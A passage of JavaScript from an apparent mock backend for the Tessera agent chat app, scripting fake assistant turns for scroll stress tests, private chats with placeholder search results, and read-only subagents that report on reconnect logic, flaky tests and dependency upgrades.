    calls: [{ name: 'read', args: { path: 'apps/tessera/ui/src/lib/follow-tail.ts' }, exec: { duration: 900, text: numbered(FOLLOW_SRC) } }],
  });
  await t.step({ pace, thinking: 'Matches what I expected. Now the long explanation, structured with headings, a table and code so every renderer path is exercised.', text: STREAM_ANSWER });
}

// ─── flood: scroll stress test ──────────────────────────────────────────────
const FLOOD_PACE = { chunk: [20, 60], delay: [25, 40] };
const FLOOD_STEPS = 5; // steps 1–4 each run 1–2 bash calls; step 5 is the final answer
const FLOOD_PHRASES = [
  'keep the tail pinned', 'no jump when a block closes', 'fold thinking in place', 'a fence opens mid-stream',
  'tables grow row by row', 'render it, do not read it', 'one markdown pass per frame', 'tail the tool output live',
  'scroll up to detach', 'come back down to re-pin', 'resize the tile now', 'keep the measured heights',
];
const floodPhrase = (i) => FLOOD_PHRASES[i % FLOOD_PHRASES.length];
function floodThinking(k) {
  return Array.from({ length: randInt(80, 150) }, (_, i) => `step ${k} · thought ${i + 1}: ${floodPhrase(i + k)}.`).join('\n');
}
/** ~150–250 lines: numbered lines, a bullet list, a ~40-line code block, a small table, more numbered lines. */
function floodText(k, final) {
  const target = randInt(150, 250);
  const head = [final ? `## Flood complete: step ${k} of ${FLOOD_STEPS}` : `## Step ${k} of ${FLOOD_STEPS}: stress batch ${k}`, ''];
  const numbered = (from, n) => Array.from({ length: n }, (_, i) => `${from + i}. step ${k} · line ${from + i}: ${floodPhrase(from + i)}`);
  const bullets = Array.from({ length: randInt(25, 40) }, (_, i) => `- **${k}.${i + 1}** ${floodPhrase(i * 5 + k)}`);
  const code = ['```rust', `fn flood_step_${k}(frame: &mut Frame) -> Result<()> {`,
    ...Array.from({ length: 38 }, (_, i) => `    let v${String(i + 1).padStart(2, '0')} = frame.measure(${k}, ${i + 1})?;`),
    '    Ok(())', '}', '```'];
  const table = ['| Row | Step | Height | Status |', '|---:|---:|---:|---|',
    ...Array.from({ length: 8 }, (_, i) => `| ${i + 1} | ${k} | ${randInt(18, 240)} px | ${i % 3 ? 'ok' : 'remeasured'} |`)];
  const first = numbered(1, 40);
  const body = [...head, ...first, '', ...bullets, '', ...code, '', ...table, ''];
  const rest = Math.max(10, target - body.length - 2);
  return [...body, ...numbered(41, rest), '', final ? 'That was the whole flood: about 2000 lines. Scroll up and back down to check the pinning.' : `Step ${k} done; running the next batch.`].join('\n');
}
function floodBash(k, run) {
  const n = randInt(60, 100);
  const lines = Array.from({ length: n }, (_, i) => `line ${String(i + 1).padStart(4, '0')} · ok  chunk ${i + 1}/${n} (step ${k}, run ${run})`);
  return {
    name: 'bash', args: { command: `./scripts/flood.sh --step ${k} --run ${run} --lines ${n}` },
    exec: { chunks: lines.map((l, i) => [l + (i < n - 1 ? '\n' : ''), randInt(20, 30)]), details: { exit_code: 0 }, text: lines.join('\n') },
  };
}
/** "flood": ~2000 lines streamed fast over five steps (thinking, markdown, live tool output) for scroll testing. */
async function scenarioFlood(t) {
  for (let k = 1; k <= FLOOD_STEPS; k++) {
    const final = k === FLOOD_STEPS;
    await t.step({
      pace: FLOOD_PACE,
      thinking: floodThinking(k),
      text: floodText(k, final),
      calls: final ? [] : Array.from({ length: randInt(1, 2) }, (_, i) => floodBash(k, i + 1)),
    });
  }
}

// ─── private chats ──────────────────────────────────────────────────────────
const PRIVATE_NOTE = '_Private chat: nothing here is saved to disk, remembered or searchable, and it is gone when you delete it or the server restarts._';
const PRIVATE_SEARCH_RE = /\?|^\s*(who|what|when|where|which|why|how|is|are|does|do|can|should)\b|\b(search|look up|find|latest|news|current|today|price|weather|best|compare|recommend|review)/i;
/** Three fake results about whatever was asked (reserved .example domains). */
function privateResults(query) {
  const topic = truncate(query || 'this', 60);
  const slug = topic.toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-|-$/g, '').slice(0, 48) || 'topic';
  return [
    { title: `${capFirst(topic)}: what you need to know`, url: `https://guide.example/${slug}`, note: 'a plain-language overview of the main options and their trade-offs' },
    { title: `${capFirst(topic)}, compared (2026)`, url: `https://compare.example/${slug}`, note: 'a side-by-side comparison, updated this year' },
    { title: `Ask the community: ${topic}`, url: `https://forum.example/t/${slug}`, note: 'first-hand experiences: useful, but anecdotal' },
  ];
}
/** Private chats only get web search: answer directly, or search once and answer. Never files, shell or bots. */
async function scenarioPrivate(t, text, rec) {
  const q = quoteOf(text, 140);
  const ack = attachmentAck(lastUserContent(rec));
  if (ack && !text.trim()) {
    await t.step({ thinking: ack.thinking, text: `${ack.text}\n\nWhat would you like to know about ${ack.count === 1 ? 'it' : 'them'}?\n\n${PRIVATE_NOTE}` });
    return;
  }
  const withAck = (s) => (ack ? `${ack.text}\n\n${s}` : s);
  if (isGreeting(text) || !PRIVATE_SEARCH_RE.test(text)) {
    await t.step({
      thinking: `Private chat, so no files, memory or history, only what they say here. "${truncate(q, 90)}" doesn't need anything current: answer directly.`,
      text: withAck(isGreeting(text)
        ? `Hi! Ask me anything. If the answer depends on something current, I'll search the web for it.\n\n${PRIVATE_NOTE}`
        : md`
Here's my take on *"${q}"*:

- Start with the simplest version that does what you need, then check it against the real requirement
- When there's a trade-off, pick the side you'd regret least in a month
- If it hinges on anything recent (prices, releases, news), ask and I'll search the web

Want me to go deeper on any part?

${PRIVATE_NOTE}`),
    });
    return;
  }
  const query = keywords(text, 6).join(' ') || q;
  const results = privateResults(query);
  await t.step({
    thinking: `"${truncate(q, 90)}" needs something current or checkable. In a private chat the web is the only tool: search once, then answer with links.`,
    text: 'Let me look that up.',
    calls: [{ name: 'web_search', args: { query }, exec: { duration: 900, text: searchResultText(query, results) } }],
  });
  await t.step({
    thinking: 'Three usable results. Lead with the answer, cite the pages, and be honest that the forum thread is anecdotal.',
    text: withAck(md`
**Short answer:** on *"${q}"*, the sources agree on the basics: start with the well-reviewed default and only pay for extras you'll actually use.

${sourceBullets(results)}

The comparison page is the most useful of the three; the forum thread is worth a skim for gotchas, but it's anecdotal.

${PRIVATE_NOTE}`),
  });
}

// ─── subagents (tools/meta.rs `agent`, engine spawn_subagents / deliver_report) ─
const readCall = (p, text) => ({ name: 'read', args: { path: p }, exec: { duration: 400, text } });
const grepCall = (pattern, p, text) => ({ name: 'grep', args: { pattern, path: p }, exec: { duration: 400, text } });
const RECONNECT_RS = md`
pub async fn connect_with_retry(endpoints: &[Endpoint], policy: &BackoffPolicy) -> Result<Conn> {
    let mut attempt = 0;
    loop {
        for ep in endpoints {
            match Conn::open(ep).await {
                Ok(conn) => return Ok(conn), // attempt starts at 0 again on the next call
                Err(err) if err.is_auth() => return Err(err),
                Err(err) => tracing::debug!(%err, attempt, "reconnect failed"),
            }
        }
        attempt += 1;
        tokio::time::sleep(backoff(policy, attempt)).await;
    }
}

fn backoff(policy: &BackoffPolicy, attempt: u32) -> Duration {
    let cap = policy.max.min(policy.base * 2u32.saturating_pow(attempt));
    cap.mul_f64(rand::random::<f64>()) // full jitter
}`;
const CLIENT_RUN_RS = md`
    pub async fn run(&self) -> Result<()> {
        loop {
            let conn = reconnect::connect_with_retry(&self.endpoints, &self.policy).await?;
            conn.call(Request::Hello { client: "tessera-cli".into(), version: VERSION.into() }).await?;
            self.resync(&conn).await?;
            self.pump(&conn).await; // returns when the socket closes
        }
    }

    async fn resync(&self, conn: &Conn) -> Result<()> {
        let mut open = self.open.lock().await;
        for (id, last) in open.iter_mut() {
            let snap = conn.call(Request::GetSession { session_id: id.clone(), since_seq: Some(*last) }).await?;
            for entry in snap.entries {
                self.events.send(ClientEvent::Entry(id.clone(), entry)).ok();
            }
            *last = snap.info.last_seq;
        }
        Ok(())
    }`;
const WS_TEST_RS = md`
async fn start_server() -> SocketAddr {
    let addr: SocketAddr = "127.0.0.1:18080".parse().unwrap();
    tokio::spawn(tessera_server::serve(test_config(addr)));
    tokio::time::sleep(Duration::from_millis(100)).await; // let the server start
    addr
}`;
const STEER_TEST_RS = md`
    #[tokio::test]
    async fn steer_injects_after_tool_batch() {
        let (agent, mut events) = test_agent(slow_tool(Duration::from_millis(30))).await;
        agent.send("start").await;
        tokio::time::sleep(Duration::from_millis(20)).await;
        agent.steer("actually, stop after this").await;
        let entries = collect_until_idle(&mut events).await;
        assert_eq!(entries[3].text(), "actually, stop after this");
    }`;
const TUNGSTENITE_CHANGELOG = [
  '# 0.28.1', '- Fix a panic when the peer closes the connection while a frame is being flushed.', '',
  '# 0.28.0', '- Update tungstenite to 0.28: close frames with a reason longer than 123 bytes are now rejected instead of truncated.',
  "- `WebSocketStream::close` now waits for the peer's close frame (with a timeout) instead of returning immediately.",
].join('\n');
/**
 * Task templates for the subagent scenario and the seeded chat. `steps` are the child's tool steps (a live
 * child runs the first 3–6), `report` its final answer, `gist`/`next` feed the parent's summary.
 */
const SUBTASKS = [
  {
    name: 'Map the reconnect path',
    prompt: 'Trace how the Tessera client reconnects after its WebSocket drops (crates/client): what schedules the retry, how the backoff is computed and when it resets, and how session state is resynchronised with `get_session { since_seq }`. Read-only: do not change any files. Give file:line for each step and flag anything that could lose or duplicate entries.',
    opener: 'Starting with every mention of reconnecting in the client.',
    steps: [
      { thinking: 'Find every place that mentions reconnecting or backoff, so I know which files matter.', call: grepCall('reconnect|backoff', 'crates/client/src', [
        'crates/client/src/lib.rs:41:mod reconnect;',
        'crates/client/src/lib.rs:117:            let conn = reconnect::connect_with_retry(&self.endpoints, &self.policy).await?;',
        'crates/client/src/reconnect.rs:12:pub struct BackoffPolicy {',
        'crates/client/src/reconnect.rs:27:pub async fn connect_with_retry(endpoints: &[Endpoint], policy: &BackoffPolicy) -> Result<Conn> {',
        'crates/client/src/reconnect.rs:36:                Err(err) => tracing::debug!(%err, attempt, "reconnect failed"),',
        'crates/client/src/reconnect.rs:44:fn backoff(policy: &BackoffPolicy, attempt: u32) -> Duration {',
      ].join('\n')) },
      { thinking: 'reconnect.rs owns the loop. Read it.', call: readCall('crates/client/src/reconnect.rs', numbered(RECONNECT_RS, 27)) },
      { thinking: 'The attempt counter is local, so every call starts at zero with no delay. Now: how is state resynchronised?', call: grepCall('since_seq|resync', 'crates/client/src', [
        'crates/client/src/lib.rs:119:            self.resync(&conn).await?;',
        'crates/client/src/lib.rs:124:    async fn resync(&self, conn: &Conn) -> Result<()> {',
        'crates/client/src/lib.rs:127:            let snap = conn.call(Request::GetSession { session_id: id.clone(), since_seq: Some(*last) }).await?;',
      ].join('\n')) },
      { thinking: 'Read run() and resync() together.', call: readCall('crates/client/src/lib.rs', numbered(CLIENT_RUN_RS, 114)) },
      { thinking: 'Check the history of this file for anything that changed the reset behaviour.', call: bashCall('git log --oneline -4 -- crates/client/src/reconnect.rs', [
        '4b7a0d2 client: wait for entry_added in the reconnect test', 'a91e3f7 client: try LAN endpoint before remote',
        '5c20d8e client: full jitter for reconnect backoff', '18f4b6a client: first reconnect loop',
      ].join('\n')) },
      { thinking: 'Does anything apply the snapshot\'s streaming field?', call: grepCall('streaming', 'crates/client/src/lib.rs', 'No matches for `streaming` in crates/client/src/lib.rs') },
    ],
    wrap: 'Enough to report: the loop itself is fine; the reset point and the ignored streaming snapshot are the two real issues.',
    report: md`
## Reconnect path

\`Client::run\` (\`crates/client/src/lib.rs:115\`) drives the loop:

1. \`connect_with_retry\` (\`reconnect.rs:27\`) tries each endpoint in order, LAN first, then remote
2. On failure it sleeps \`backoff(attempt)\`: full jitter over \`base · 2^attempt\`, capped at \`max\` (\`reconnect.rs:44\`)
3. Once connected: \`hello\`, then \`resync\` (\`lib.rs:124\`) calls \`get_session { since_seq }\` for every open session
4. \`pump\` forwards events until the socket closes, and the loop starts over

**Problems**
- The attempt counter lives inside \`connect_with_retry\`, so it resets on every successful handshake. A server that accepts and immediately drops connections gets hammered: the first retry has no delay at all
- \`resync\` ignores \`snap.streaming\`, so a reply that was mid-stream stays blank until its next delta arrives

~~~rust
let healthy = tokio::time::timeout(Duration::from_secs(5), self.pump(&conn)).await.is_err();
if healthy { attempt = 0; }
~~~

**Recommendation:** keep the attempt counter in \`run\` and reset it only after ~5 s of healthy connection (above), and apply \`snap.streaming\` in \`resync\`. Both are small changes contained in \`crates/client\`.`,
    gist: 'the retry loop is sound, but the backoff resets on every handshake (a flapping server gets hammered) and `resync` drops the in-progress stream',
    next: 'move the backoff reset to "healthy for 5 s" in `crates/client`',
  },
  {
    name: 'Audit test flakiness',
    prompt: 'Find tests in the Tessera workspace that are likely to be flaky: sleeps used for synchronisation, timeouts under a second, shared global state (ports, temp dirs, env vars) and order-dependent assertions. Read-only: do not change any files. Rank the worst offenders with file:line and a one-line fix for each.',
    opener: 'Looking for sleeps first; they are the usual suspects.',
    steps: [
      { thinking: 'Sleeps used for synchronisation are the classic cause. Grep for them.', call: grepCall('sleep\\(', 'crates', [
        'crates/client/tests/reconnect.rs:88:    tokio::time::sleep(Duration::from_millis(50)).await;',
        'crates/server/tests/ws.rs:37:    tokio::time::sleep(Duration::from_millis(100)).await; // let the server start',
        'crates/core/src/agent.rs:612:        tokio::time::sleep(Duration::from_millis(20)).await;',
      ].join('\n')) },
      { thinking: 'Sub-second timeouts next.', call: grepCall('from_millis\\(\\d{1,3}\\)\\)', 'crates', [
        'crates/client/tests/reconnect.rs:61:    let snap = timeout(Duration::from_millis(500), client.get_session(&id, Some(last))).await??;',
        'crates/server/tests/pair.rs:23:    let resp = timeout(Duration::from_millis(250), pair(&addr, code)).await??;',
      ].join('\n')) },
      { thinking: 'How many tests are there in total, for scale?', call: bashCall("cargo test --workspace -q -- --list 2>/dev/null | grep -c ': test$'", '47') },
      { thinking: 'The server test sleeps "to let the server start". Read it.', call: readCall('crates/server/tests/ws.rs', numbered(WS_TEST_RS, 34)) },
      { thinking: 'And the agent test that sleeps 20 ms.', call: readCall('crates/core/src/agent.rs', numbered(STEER_TEST_RS, 607)) },
      { thinking: 'Shared state: environment variables are process-wide.', call: bashCall('grep -rn "set_var" crates/*/tests', [
        'crates/server/tests/ws.rs:12:    std::env::set_var("TESSERA_HOME", tmp.path());',
        'crates/server/tests/pair.rs:9:    std::env::set_var("TESSERA_HOME", tmp.path());',
      ].join('\n')) },
      { thinking: 'Are the env-var tests serialised anywhere?', call: grepCall('serial_test|#\\[serial\\]', 'crates', 'No matches for `serial_test|#\\[serial\\]` in crates') },
    ],
    wrap: 'Four real offenders. Rank by how often they would bite in CI.',
    report: md`
## Flaky-test audit

47 tests in the workspace; four are timing- or state-dependent. Worst first:

1. \`crates/server/tests/ws.rs:35\`: fixed port \`18080\` plus a 100 ms sleep "to let the server start". Breaks under parallel runs and on slow CI boxes. **Fix:** bind \`127.0.0.1:0\` and return the real address
2. \`crates/server/tests/{ws,pair}.rs\`: both \`set_var("TESSERA_HOME")\` with no serialisation, and env vars are process-wide. **Fix:** pass the home directory through the config
3. \`crates/core/src/agent.rs:612\`: \`steer_injects_after_tool_batch\` sleeps 20 ms and hopes the 30 ms tool is still running. **Fix:** wait for \`ToolStarted\` before steering
4. \`crates/client/tests/reconnect.rs:61\`: a 500 ms timeout on a resync is tight on CI. **Fix:** 5 s; it only guards against a hang

~~~sh
cargo test --workspace -- --test-threads=16   # reproduces 1 and 2 within a few runs
~~~

No assertion depends on test order.

**Recommendation:** fix 1 and 2 first (they explain most CI failures), then 3.`,
    gist: 'four timing- or state-dependent tests; the fixed port and start-up sleep in `server/tests/ws.rs` and the unserialised `TESSERA_HOME` env var explain most CI failures',
    next: 'bind port 0 and drop `set_var` in the server tests',
  },
  {
    name: 'Survey upstream fixes',
    prompt: 'Check whether the WebSocket stack Tessera depends on (tokio-tungstenite, axum, tokio) has fixed anything since our pinned versions that touches close handling, broadcast lag or reconnects. Read-only: do not change any files or Cargo.lock. Summarise what is relevant to us and whether upgrading is worth it.',
    opener: 'First, which versions are we pinned to?',
    steps: [
      { thinking: 'Pinned versions from Cargo.lock.', call: bashCall('grep -A1 -E \'^name = "(tokio|tokio-tungstenite|axum)"$\' Cargo.lock', [
        'name = "axum"', 'version = "0.8.6"', '--', 'name = "tokio"', 'version = "1.48.0"', '--', 'name = "tokio-tungstenite"', 'version = "0.27.0"',
      ].join('\n')) },
      { thinking: 'Latest tokio-tungstenite?', call: bashCall('cargo search tokio-tungstenite --limit 1', 'tokio-tungstenite = "0.28.1"    # Tokio binding for Tungstenite, the Lightweight stream-based WebSocket implementation') },
      { thinking: 'Two releases ahead. Read the changelog.', call: readCall('~/.cargo/registry/src/index.crates.io-1949cf8c6b5b557f/tokio-tungstenite-0.28.1/CHANGELOG.md', numbered(TUNGSTENITE_CHANGELOG)) },
      { thinking: 'The close() change matters only if we call close. Do we?', call: grepCall('\\.close\\(', 'crates', [
        'crates/server/src/ws.rs:97:    let _ = socket.close().await;', 'crates/client/src/lib.rs:156:        conn.close().await.ok();',
      ].join('\n')) },
      { thinking: 'Now axum.', call: bashCall('cargo search axum --limit 1', 'axum = "0.8.7"    # Web framework that focuses on ergonomics and modularity') },
      { thinking: 'One patch release. What changed?', call: readCall('~/.cargo/registry/src/index.crates.io-1949cf8c6b5b557f/axum-0.8.7/CHANGELOG.md', numbered([
        '# 0.8.7', '- **fixed:** `WebSocketUpgrade` no longer drops the first message when the client sends it in the same packet as the upgrade request.',
      ].join('\n'))) },
    ],
    wrap: 'Both upgrades are cheap and relevant. Summarise in a table.',
    report: md`
## Upstream fixes since our pins

| Crate | Pinned | Latest | Relevant? |
|---|---|---|---|
| tokio-tungstenite | 0.27.0 | 0.28.1 | **Yes** |
| axum | 0.8.6 | 0.8.7 | Yes, small |
| tokio | 1.48.0 | 1.48.0 | No change |

- **tokio-tungstenite 0.28.1** fixes a panic when the peer closes mid-flush: exactly what a phone dropping off Wi-Fi does
- **0.28.0** makes \`close()\` wait for the peer's close frame, so \`socket.close().await\` in \`crates/server/src/ws.rs:97\` becomes a clean shutdown
- **axum 0.8.7** stops dropping a message sent in the same packet as the upgrade (our client's \`hello\` can be)

**Recommendation:** upgrade both: a patch bump for axum and one minor for tokio-tungstenite. The only behaviour change is \`close()\` waiting for the peer, which our code already expects.`,
    gist: 'worth upgrading: tokio-tungstenite 0.28.1 fixes a panic on close mid-flush, and axum 0.8.7 stops dropping a first message sent with the upgrade',
    next: 'bump tokio-tungstenite to 0.28.1 and axum to 0.8.7',
  },
];
/** How long each live child runs: tool steps and per-tool duration (ms). Rotated per message. */
const CHILD_PROFILES = [{ steps: 3, lo: 500, hi: 900 }, { steps: 5, lo: 700, hi: 1100 }, { steps: 6, lo: 1100, hi: 1800 }];
let batchCounter = 0;
const numberWord = (n) => ['no', 'one', 'two', 'three', 'four', 'five', 'six', 'seven', 'eight'][n] ?? String(n);
const reportHeader = (name, steps, took, child) => `[Report from subagent "${name}" · ${steps} steps · ${took} · session ${child}]\n\n`;
function startedText(started, model, cwd) {
  return `${started.map(([name, id, info]) => {
    const active = info?.model ?? model;
    return `- ${name} | ${active.provider}/${active.model} | queued | ${info?.cwd ?? cwd} | ${id} · thinking ${info?.thinking ?? 'auto'}`;
  }).join('\n')}\nReports arrive here. Tell the user; don't poll.`;
}
/** The parent's wrap-up once reports are in (background summary turn, or the answer after a foreground run). */
function subagentSummary(intro, agents) {
  const ok = agents.filter((a) => a.result?.ok);
  const lines = agents.map((a) => `- **${a.name}:** ${a.result?.ok ? a.task.gist : 'stopped before it finished, so there is nothing to act on yet'}`);
  const next = ok.map((a) => a.task.next);
  const plan = next.length > 1 ? next.map((s, i) => `(${i + 1}) ${s}`).join(', ') : next[0];
  return md`
${intro} Here's the short version:

${lines.join('\n')}

${plan ? `**What I'd do next:** ${plan}. Each is small and independent. Want me to start on a branch and run the suite afterwards?` : 'Nothing finished, so there are no findings yet. Want me to run them again?'}`;
}
/** A child's own turn: 3–6 short tool steps, then its report. */
function childScenario(task, profile) {
  return async (t) => {
    const steps = task.steps.slice(0, Math.max(1, Math.min(profile.steps, task.steps.length)));
    for (const [i, s] of steps.entries()) {
      const ms = randInt(profile.lo, profile.hi);
      const exec = s.call.exec.chunks?.length
        ? { ...s.call.exec, chunks: s.call.exec.chunks.map(([c, d], j) => [c, j === 0 ? d + ms : d]) }
        : { ...s.call.exec, duration: ms };
      await t.step({ thinking: s.thinking, text: i === 0 ? task.opener : '', calls: [{ ...s.call, exec }] });
    }
    await t.step({ thinking: task.wrap, text: task.report });
  };
}
/** What a finished child produced: its last assistant text, or why it did not finish. */
function subResult(child, outcome) {
  if (outcome === 'ok') {
    const last = child?.entries.findLast((e) => e.kind === 'assistant' && textOf(e.content).trim());
    if (last) return { ok: true, text: textOf(last.content).trim() };
    return { ok: false, error: 'the subagent finished without a final answer' };
  }
  return { ok: false, error: outcome === 'aborted' ? 'stopped by the user' : 'the subagent failed' };
}
const MAX_SUBAGENTS = 4; // engine: config `agent.max_subagents`, the default number at once in a chat
const HELPER_MAX = 0xffff_ffff; // engine/helper_limits.rs MAX_LIMIT
const HELPER_CAPACITY = 16; // engine/helper_limits.rs: what this "machine" carries at once, all chats together
/** How many helpers `parentId` may have working at once (Infinity: no limit). */
function chatLimit(slots, parentId) {
  const own = state.sessions.get(parentId)?.info.helper_limits?.at_once;
  if (!slots.enabled) return 0;
  const n = own ?? slots.max;
  return n === 0 ? Infinity : n;
}
const roomFor = (slots, parentId) => slots.busy < slots.capacity && (slots.chats.get(parentId) ?? 0) < chatLimit(slots, parentId);
function takeSlot(slots, parentId, delta) {
  slots.busy += delta;
  slots.chats.set(parentId, (slots.chats.get(parentId) ?? 0) + delta);
}
/**
 * Create a child session under `parent` (engine start_child) and run its turn once a subagent slot is free
 * (engine finish_child); `onDone(outcome)` when it ends. A child waiting for a slot already has its prompt, 0
 * steps, status running and `helper_queued`. `task.scenario()` overrides the default child turn.
 */
function startChild(parent, task, profile, onDone) {
  const p = parent.info;
  const slots = state.slots;
  // Its chat's turn order first: never ahead of an earlier one still waiting.
  const free = roomFor(slots, p.id) && !slots.queue.some((w) => w.parent === p.id);
  const child = createSession({
    kind: 'subagent', title: `↳ ${task.name}`, cwd: task.cwd ?? p.cwd, model: task.model ?? p.model, thinking: p.thinking,
    permission: task.readonly === false ? p.permission : 'read_only', parent_id: p.id, private: !!p.private, status: 'running',
    ...(task.agent ? { role: task.agent } : {}),
    ...(sessionBot(parent) ? { bot_id: p.bot_id } : {}),
  });
  if (task.parent_call) child.info.parent_call = task.parent_call;
  child.info.helper_owner = 'tessera';
  if (!free) child.info.helper_queued = true; // still `running` for older apps
  child.bridgedHelper = !!task.parent_call;
  // Its task is the starting agent's words (its bot, or the chat), not the user's.
  addEntry(child, { kind: 'user', content: [{ type: 'text', text: task.prompt }], author: sessionBot(parent) ? p.bot_id : `chat:${p.id}` });
  child.info.preview = computePreview(child.entries);
  emitSession(child);
  const run = () => {
    let released = false;
    startTurn(child, task.prompt, task.scenario?.() ?? childScenario(task, profile), (outcome) => {
      if (!released) { released = true; takeSlot(slots, p.id, -1); pumpSlots(slots); }
      onDone(outcome);
    });
  };
  if (free) {
    takeSlot(slots, p.id, 1);
    run();
  } else {
    slots.queue.push({ id: child.info.id, parent: p.id, onDone, start: () => { delete child.info.helper_queued; child.info.status = 'running'; emitSession(child); run(); } });
  }
  return child;
}
/** Start waiting children, in order within each chat, while there is room. */
function pumpSlots(slots) {
  if (slots !== state.slots) return;
  const blocked = new Set();
  for (const w of [...slots.queue]) {
    if (!state.sessions.has(w.id)) { slots.queue.splice(slots.queue.indexOf(w), 1); w.onDone('aborted'); continue; }
    if (blocked.has(w.parent) || !roomFor(slots, w.parent)) { blocked.add(w.parent); continue; }
    slots.queue.splice(slots.queue.indexOf(w), 1);
    takeSlot(slots, w.parent, 1);
    w.start();
  }
}
/** Stop a child that is still waiting for a slot (it never runs); false when it isn't waiting. */
function unqueueChild(id) {
  const i = state.slots.queue.findIndex((w) => w.id === id);
  if (i < 0) return false;
  const [w] = state.slots.queue.splice(i, 1);
  const child = state.sessions.get(id);
  if (child) { delete child.info.helper_queued; setStatus(child, 'interrupted'); addEntry(child, { kind: 'notice', level: 'info', text: 'Stopped before it started.' }); }
  w.onDone('aborted');
  return true;
}
/** Stop a child, running or waiting. */
function stopChild(id) {
  const c = state.sessions.get(id);
  if (c?.turn) { abortTurn(c); if (c.info.steps === 0) setStatus(c, 'interrupted'); return true; }
  return unqueueChild(id);
}
/** `agent` with wait:false: start the children and return at once (the tool result the engine gives). */
function spawnBackground(parent, tasks, profiles, { summary } = {}) {
  const batch = { id: ++batchCounter, agents: [], stopped: false, summarized: false, summary };
  parent.batches.push(batch);
  for (const [i, task] of tasks.entries()) {
    const agent = { name: task.name, task, child: null, started: now(), done: false, stopped: false, result: null };
    batch.agents.push(agent);
    agent.child = startChild(parent, task, profiles[i], (outcome) => deliverReport(parent, batch, agent, outcome)).info.id;
  }
  return {
    text: startedText(batch.agents.map((a) => [a.name, a.child, state.sessions.get(a.child)?.info]), parent.info.model, parent.info.cwd),
    details: { subagents: batch.agents.map((a) => ({ name: a.name, session_id: a.child, background: true })) },
  };
}
/** A background child ended: post its report on the parent (engine deliver_report). */
function deliverReport(parent, batch, agent, outcome) {
  if (agent.done) return;
  agent.done = true;
  const child = state.sessions.get(agent.child);
  agent.result = subResult(child, outcome);
  if (state.sessions.get(parent.info.id) !== parent) return; // parent deleted (or state reset)
  const secs = Math.round((now() - agent.started) / 1000);
  const took = secs >= 60 ? `${Math.floor(secs / 60)} min` : `${secs} s`;
  const body = agent.result.ok ? agent.result.text : `The subagent did not finish: ${agent.result.error}`;
  const content = [{ type: 'text', text: reportHeader(agent.name, child?.info.steps ?? 0, took, agent.child) + body }];
  const author = `subagent:${agent.child}`;
  if (parent.turn) { // read at the parent's next step; never shown in `queued`
    parent.steers.push({ content, author });
    return;
  }
  addEntry(parent, { kind: 'user', content, author });
  parent.info.preview = computePreview(parent.entries);
  emitSession(parent);
  maybeSummarize(parent);
}
/** Once a whole (not stopped) batch has reported and the parent is idle, the parent sums up. */
function maybeSummarize(parent) {
  if (parent.turn || parent.compactTimer) return false;
  const batch = parent.batches.find((b) => !b.summarized && !b.stopped && b.agents.every((a) => a.done));
  if (!batch) return false;
  batch.summarized = true;
  parent.info.status = 'running';
  emitSession(parent);
  startTurn(parent, '', (t) => (batch.summary ?? scenarioSubagentSummary)(t, batch));
  return true;
}
/** Stop the background children of `parent` (abort/delete, like the engine's stop_background). */
function stopBackground(parent) {
  let n = 0;
  for (const batch of parent.batches) {
    const live = batch.agents.filter((a) => !a.done);
    if (!live.length) continue;
    batch.stopped = true;
    for (const agent of live) agent.stopped = true;
    // Waiting children first, so a stopped running one doesn't hand its slot to a sibling. Either way the
    // child's onDone delivers the "did not finish" report.
    for (const agent of live) unqueueChild(agent.child);
    for (const agent of live) if (!agent.done && !stopChild(agent.child)) deliverReport(parent, batch, agent, 'aborted');
    n += live.length;
  }
  return n;
}
/** `agent` with wait:true: stream progress, keep the call open until every child is done, return all reports. A message
 * of the user's ends the wait: the children work on, and each reports by itself (engine/subagents.rs let_go). */
async function runForeground(turn, rt, tasks, profiles) {
  turn.toolOutput(rt, `Running ${tasks.length} subagent(s): ${tasks.map((x) => x.name).join(', ')}\n`);
  const agents = tasks.map((task) => ({ name: task.name, task, child: null, started: now(), done: false, result: null }));
  let batch = null;
  const all = Promise.all(agents.map((agent, i) => new Promise((resolve) => {
    agent.child = startChild(turn.rec, agent.task, profiles[i], (outcome) => {
      if (batch) return deliverReport(turn.rec, batch, agent, outcome);
      agent.done = true;
      agent.result = subResult(state.sessions.get(agent.child), outcome);
      resolve();
    }).info.id;
  })));
  // Aborting the parent stops its foreground children too.
  turn.foregroundHelpers = true;
  try {
    const ended = await turn.unlessSpoken((done) => {
      all.then(done);
      return () => { if (turn.cancelled) { agents.forEach((a) => unqueueChild(a.child)); agents.forEach((a) => stopChild(a.child)); } };
    });
    if (ended === WROTE) {
      batch = { id: ++batchCounter, agents: agents.filter((a) => !a.done), stopped: false, summarized: false };
      turn.rec.batches.push(batch);
      return { text: `${USER_SPOKE} The subagents work on, and each reports here when it is done.`, details: { subagents: agents.map((a) => ({ name: a.name, session_id: a.child, background: true })) }, gave_way: true };
    }
  } finally {
    turn.foregroundHelpers = false;
  }
  turn.subagents = agents;
  const text = agents.map((a) => (a.result.ok ? `## ${a.name} (session ${a.child})\n${a.result.text}`
    : `## ${a.name} (failed) (session ${a.child})\nThe subagent did not finish: ${a.result.error}`)).join('\n\n');
  return {
    text, is_error: agents.every((a) => !a.result.ok),
    details: { subagents: agents.map((a) => ({ name: a.name, session_id: a.child, background: false })) },
  };
}
/** "subagent|parallel|delegate|research": split the work across 2–3 read-only subagents. */
/** The agent definitions (roles) the subagents scenario starts its tasks with; the third has none. */
const SUBTASK_ROLES = ['explore', 'review'];
async function scenarioSubagents(t, text, rec) {
  const bridge = rec.info.model.provider === 'claude-code';
  const wait = /\b(wait|foreground)\b/i.test(text);
  const tasks = SUBTASKS.slice(0, /\b(two|2)\b/i.test(text) ? 2 : 3).map((x, i) => (SUBTASK_ROLES[i] ? { ...x, agent: SUBTASK_ROLES[i] } : x));
  const shift = hashStr(text) % CHILD_PROFILES.length;
  const profiles = tasks.map((_, i) => CHILD_PROFILES[(i + shift) % CHILD_PROFILES.length]);
  const n = numberWord(tasks.length);
  await t.step({
    thinking: `This splits into ${n} independent investigations, and each would mean reading a lot of code. Delegate them to read-only subagents with self-contained prompts` +
      (wait ? ", and wait for the reports: I can't answer without them." : ' in the background, so the user can keep going while they work.'),
    text: wait ? `This splits into ${n} independent pieces, so I'll hand them to subagents and wait for their reports.`
      : `This splits into ${n} independent pieces. I'll hand them to subagents that run in the background, so you can keep chatting while they work.`,
    calls: [{
      name: bridge ? 'agents' : 'agent',
